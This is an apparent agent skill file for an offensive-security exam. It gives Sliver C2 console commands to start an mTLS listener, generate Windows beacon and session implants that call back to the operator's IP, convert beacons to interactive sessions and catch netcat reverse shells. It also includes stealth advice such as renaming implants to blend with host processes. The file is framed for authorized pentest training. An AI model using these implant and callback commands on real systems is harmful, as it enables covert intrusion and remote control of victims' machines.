---
name: c2-sliver
description: >-
  OSAI exam C2 skill: minimal Sliver workflow - mTLS listener, beacon
  generation, session implant generation, and beacon-to-session conversion,
  with stealth notes and evidence reminders. Converted from
  reference/sliver-usage.md (canonical version now lives here). Pair with
  collection/payload-zero-loader.md for packing beacon shellcode.
---

# C2 - Sliver (minimal exam workflow)

Authorized OSAI exam use only. Work only against assigned targets.
Verified against https://sliver.sh/docs (2026-12-25); `help` and
`<COMMAND> --help` in the console always show current flags.
Sliver client path: `collection/tools-locations.md`. For packing the beacon
shellcode before delivery, see `collection/payload-zero-loader.md`.

Tokens: `<KALI_OSAI_IP>` = Kali IP on the OSAI/target network (usually `tun0`,
via `ip a`) - the only address baked into implants. All commands run in the
sliver console on Kali (`sliver >` prompt).

## 1. Start

```bash
sliver                                        # start the console
# after a reboot: systemctl start sliver (if installed as a service)
```

Sliver should already be installed before the exam (pre-exam checklist in
`tools-locations.md`). If the console is missing on exam day, install it
using exactly the `sliver` line from `collection/tools-to-install.txt` and
log the install in the activity log - but NEVER reinstall or update a Sliver
that is already present (tools-locations AGENT RULE 2).

## 2. Listener

```
sliver > mtls                  # mTLS listener, default tcp/8888 (recommended - encrypted, authenticated)
sliver > jobs                  # list listeners; `jobs kill <JOB_ID>` stops one
```

## 3. Beacon generation (default workflow - quieter than a session)

```
sliver > generate beacon --mtls <KALI_OSAI_IP>:8888 --os windows --arch amd64 --format exe --seconds 60 --jitter 30 --save . -N beac
```

- `--seconds` = check-in interval, `--jitter` = randomization (percent).
- Deliver the produced EXE to the target (raw, or packed per
  `collection/payload-zero-loader.md`); first check-in appears within
  `--seconds`.
- `--format shellcode` instead of `exe` when feeding a packer.

## 4. Session generation (interactive implant)

```
sliver > generate --mtls <KALI_OSAI_IP>:8888 --os windows --arch amd64 --format exe --save . -N sess
```

## 5. Beacon -> session

```
sliver > sessions                 # list interactive sessions
sliver > beacons                  # list beacons; `beacons watch` for live check-ins
sliver > use <BEACON_ID>       # interact (blue prompt = beacon, red = session)
sliver (BEACON) > interactive     # task the beacon to open an interactive session
sliver (BEACON) > tasks           # list tasks; `tasks fetch <TASK_ID>` shows old output
sliver (SESSION) > close          # close the session, beacon keeps checking in
```

- `interactive` works only over C2 protocols compiled into the implant (here:
  mTLS from the `--mtls` flag).
- Some commands (`shell`, `portfwd`) only work over interactive sessions - run
  `interactive` first. Pivots through the implant: `collection/pivoting.md`.

**Non-Sliver reverse shells:** if you deliver a plain reverse shell (not a
Sliver implant), catch it on Kali with `rlwrap nc -nlvp <PORT>` bound on
`<KALI_OSAI_IP>`; choose `<PORT>` per engagement, never reuse a port across
shells, and log the listener in the target ledger.

## Stealth notes

- Beacons check in on a timer with jitter - far quieter than a persistent
  interactive session. Default to beacon; go interactive only for commands
  that require it, then `close` back to beacon.
- mTLS is encrypted and certificate-authenticated; do not downgrade to plain
  HTTP C2 unless the exercise requires it.
- Implant filenames: rename to blend with the host's normal processes before
  delivery (operator decision per target).

## Evidence

- Screenshot the first beacon check-in (`beacons watch`) with the target
  identity visible; log the generate/deliver commands in the activity log.
- Flags/objectives retrieved through the session follow the mandatory flag
  checkpoint (`collection/priv-esc.md` / skill 12 section 6) immediately.

## Troubleshooting

- No check-in: verify `jobs` shows the listener, the implant was generated
  with `--mtls <KALI_OSAI_IP>:8888` (not the LAN IP), and the target can reach
  Kali on 8888. Regenerate with `--debug` if still silent.
